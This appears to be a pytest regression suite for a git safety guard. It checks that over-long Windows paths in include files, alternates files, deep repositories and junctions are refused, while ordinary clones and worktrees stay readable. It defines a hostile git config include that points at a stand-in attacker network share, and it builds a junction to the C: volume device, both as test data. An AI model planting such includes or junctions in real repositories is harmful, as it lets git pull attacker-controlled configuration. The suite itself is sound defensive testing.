"""Long-path regressions, round 3: a path the guard cannot check is refused by length.

Round 3 removes the ``\\\\?\\`` read-through and puts one rule in the filesystem
access layer: on Windows, any path the guard derives whose absolute form (raw or
normalized) is at or past the limit -- 260 characters for a file, 256 for a
directory listing -- is a refusal with ``path too long to check safely``.

Every fixture is built to an exact target length from a *short* private root: on
Windows at the drive root, on POSIX in the writable temporary directory. The
machine's TEMP length never decides the Windows outcome and no test skips because
TEMP is long. The volume GUID and every UNC spelling are data only: nothing here
opens a share, and the guard itself never gets past the length refusal to touch
the device.
"""

from __future__ import annotations

import ctypes
import os
import subprocess
import tempfile
from pathlib import Path

import pytest

from _report_support import git_env, make_repo, remove_tree
from redrabbit import _guard

LP = "\\\\?\\"
NETWORK_INCLUDE = "[include]\n\tpath = //192.0.2.1/attacker-share/pwn.cfg\n"
BENIGN_INCLUDE = "[core]\n\tabbrev = 23\n"
windows_only = pytest.mark.skipif(os.name != "nt", reason="long-path limits are a Windows behaviour")


def _drive_root() -> str:
    return os.path.splitdrive(os.path.abspath(__file__))[0] + os.sep


@pytest.fixture
def short_root():
    """A fresh short private folder, removed afterwards. On Windows never goes near TEMP."""
    root = tempfile.mkdtemp(dir=_drive_root()) if os.name == "nt" else tempfile.mkdtemp(prefix="rr-")
    try:
        yield root
    finally:
        remove_tree(LP + root if os.name == "nt" else root)


def _exact_dir(base: str, target: int) -> str:
    """A directory of exactly ``target`` characters under the short ``base``, made via ``\\\\?\\``."""
    path = base
    budget = target - len(path)
    while budget > 0:
        component = min(255, budget - 1)  # the separator costs one of the budget
        if component < 1:
            break
        path = os.path.join(path, "d" * component)
        budget = target - len(path)
    os.makedirs(LP + path, exist_ok=True)
    assert len(path) == target, (len(path), target)
    return path


def _exact_file(base: str, target: int, leaf: str = "f") -> str:
    """A file of exactly ``target`` characters under ``base`` (leaf is the last component)."""
    parent = _exact_dir(base, target - len(leaf) - 1)
    path = os.path.join(parent, leaf)
    assert len(path) == target, (len(path), target)
    return path


def _write(path: str, data: str | bytes) -> None:
    os.makedirs(LP + os.path.dirname(path), exist_ok=True)
    with open(LP + path, "wb") as handle:
        handle.write(data.encode("ascii") if isinstance(data, str) else data)


def _junction(path: str, target: str) -> None:
    os.makedirs(LP + os.path.dirname(path), exist_ok=True)
    subprocess.run(["cmd", "/c", "mklink", "/J", LP + path, target], capture_output=True, check=True, text=True)


def _append_config(repo, text: str) -> None:
    with (repo.path / ".git" / "config").open("a", encoding="ascii", newline="\n") as handle:
        handle.write(text)


def _no_git(monkeypatch) -> None:
    monkeypatch.setattr(subprocess, "Popen", lambda *a, **k: pytest.fail("Git started"))
    monkeypatch.setattr(subprocess, "run", lambda *a, **k: pytest.fail("Git started"))


def _volume_guid() -> str:
    buf = ctypes.create_unicode_buffer(261)
    if ctypes.windll.kernel32.GetVolumeNameForVolumeMountPointW("C:\\", buf, 261):
        return buf.value
    # data-only fallback matching this machine: never opened.
    return LP + "Volume{d55c05d4-888e-4d71-b2fe-95d9604a7462}" + "\\"


# --------------------------------------------------------------------------- the round-1/2 cases, now refused by length


@windows_only
def test_a_benign_268_character_include_cannot_start_git(short_root, monkeypatch):
    """A repository whose config includes a 268-character local file (no network inside).

    Round 2 read the file through ``\\\\?\\`` and, finding nothing, let git start.
    Round 3 refuses the include by length before reading it.
    """
    repo = make_repo(Path(short_root))
    deep = _exact_file(short_root, 268, "p.cfg")
    assert len(deep) >= 260
    _write(deep, BENIGN_INCLUDE)
    _append_config(repo, f"[core]\n\tlongpaths = true\n[include]\n\tpath = {deep.replace(chr(92), '/')}\n")
    _no_git(monkeypatch)
    done = _guard.run_git(["cat-file", "-t", repo.base_commit], str(repo.path), timeout=5)
    assert isinstance(done, _guard.GitRefused), done
    assert done.returncode == 128 and done.stdout == ""
    assert "path too long to check safely" in done.stderr, done.stderr


@windows_only
def test_a_265_character_alternates_file_is_refused_by_length(short_root, monkeypatch):
    """A git dir whose ``objects/info/alternates`` sits at 265 characters is refused by length."""
    root = _exact_dir(short_root, 236)
    git_dir = os.path.join(root, ".git")
    alternates = os.path.join(git_dir, "objects", "info", "alternates")
    assert len(alternates) == 265, len(alternates)
    _write(alternates, "some-local-alternate-objects-dir\n")
    _no_git(monkeypatch)
    done = _guard.run_git(["cat-file", "-t", "a" * 40], root, timeout=5)
    assert isinstance(done, _guard.GitRefused), done
    assert done.returncode == 128 and done.stdout == ""
    assert "path too long to check safely" in done.stderr, done.stderr


@windows_only
def test_a_genuine_repository_deeper_than_the_limit_is_refused_with_a_clear_reason(short_root):
    """A repository whose root exceeds 260 characters is refused with the clear reason."""
    root = _exact_dir(short_root, 275)
    git_dir = os.path.join(root, ".git")
    commit = _write_repo(git_dir)
    done = _guard.run_git(["cat-file", "-t", commit], root, timeout=10)
    assert isinstance(done, _guard.GitRefused), done
    assert done.returncode == 128 and done.stdout == ""
    assert "path too long to check safely" in done.stderr, done.stderr


# --------------------------------------------------------------------------- links and junctions past the limit


@windows_only
def test_a_junction_to_a_device_at_a_long_path_is_refused(short_root, monkeypatch):
    """The review's 262-character junction whose target is the C: volume device path.

    Round 2's plain walk could not see the link past 260 characters and read through
    it. Round 3 refuses the junction path by length before any lstat or readlink, so
    the device is never touched.
    """
    deep = _exact_dir(short_root, 260)
    junction = os.path.join(deep, "j")
    _junction(junction, _volume_guid())
    try:
        # The guard never stats or readlinks the junction or the device target.
        probe = junction + os.sep + "Windows" + os.sep + "win.ini"
        with pytest.raises(ValueError, match="path too long to check safely"):
            _guard.reaches_network(probe)
        with pytest.raises(ValueError, match="path too long to check safely"):
            _guard._local_text(probe)
    finally:
        os.rmdir(LP + junction)


@windows_only
def test_a_junction_whose_own_path_is_past_the_limit_is_refused(short_root):
    """A junction to a plain local directory, placed past 260 characters, is refused.

    The link cannot be inspected at that length, so the guard refuses rather than
    assuming it is not a link (the round-2 blind spot).
    """
    target = os.path.join(short_root, "target")
    os.makedirs(target, exist_ok=True)
    deep = _exact_dir(short_root, 260)
    junction = os.path.join(deep, "j")
    _junction(junction, target)
    try:
        with pytest.raises(ValueError, match="path too long to check safely"):
            _guard.reaches_network(junction)
    finally:
        os.rmdir(LP + junction)


# --------------------------------------------------------------------------- ordinary repositories stay readable


def test_a_short_clone_stays_readable(short_root):
    repo = make_repo(Path(short_root))
    done = _guard.run_git(["cat-file", "-t", repo.base_commit], str(repo.path), timeout=10)
    assert done.returncode == 0 and done.stdout == "commit\n", done


def test_a_linked_worktree_stays_readable(short_root):
    repo = make_repo(Path(short_root))
    worktree = os.path.join(short_root, "wt")
    # ``worktree add`` checks out the new worktree (touching TEMP) and, unlike the
    # guard's own git, would read the global config at $HOME — both can be long.
    # Point TEMP at the short root and null the config, so the fixture is independent
    # of the machine's TEMP and HOME.
    env = {**git_env(), "TEMP": short_root, "TMP": short_root}
    subprocess.run(["git", "-C", str(repo.path), "worktree", "add", "--detach", worktree],
                   capture_output=True, check=True, env=env)
    done = _guard.run_git(["cat-file", "-t", repo.base_commit], worktree, timeout=10)
    assert done.returncode == 0 and done.stdout == "commit\n", done


@windows_only
def test_a_deep_but_legal_path_near_the_limit_stays_readable(short_root):
    """A valid repository at a deep-but-legal path (under the length limit) is not refused.

    The root is deep enough that ``<root>/.git/objects/info/alternates`` -- the
    longest fixed path the guard checks -- is just under 260 characters, and the
    guard reads it and reports no network, device or length problem. The git objects
    are written directly, so the fixture does not depend on git's own lower directory
    limit.
    """
    root = _exact_dir(short_root, 225)
    git_dir = os.path.join(root, ".git")
    _write_repo(git_dir)
    # The longest fixed path the guard checks (http-alternates) is just under 260.
    assert len(os.path.join(git_dir, "objects", "info", "http-alternates")) < 260
    assert _guard.repo_network_problem(root) is None


# --------------------------------------------------------------------------- helpers


def _write_repo(git_dir: str) -> str:
    """Write a valid commit tree at ``git_dir`` through ``\\\\?\\`` and return the commit id."""
    import hashlib
    import zlib

    def obj(kind: str, data: bytes) -> str:
        raw = kind.encode() + b" " + str(len(data)).encode() + b"\0" + data
        oid = hashlib.sha1(raw).hexdigest()
        _write(os.path.join(git_dir, "objects", oid[:2], oid[2:]), zlib.compress(raw))
        return oid

    tree = obj("tree", b"")
    commit = obj("commit", f"tree {tree}\nauthor T <t@example.invalid> 1 +0000\n"
                            "committer T <t@example.invalid> 1 +0000\n\np\n".encode())
    _write(os.path.join(git_dir, "HEAD"), "ref: refs/heads/main\n")
    _write(os.path.join(git_dir, "refs", "heads", "main"), commit + "\n")
    _write(os.path.join(git_dir, "config"), "[core]\n\trepositoryformatversion = 0\n\tbare = false\n")
    return commit
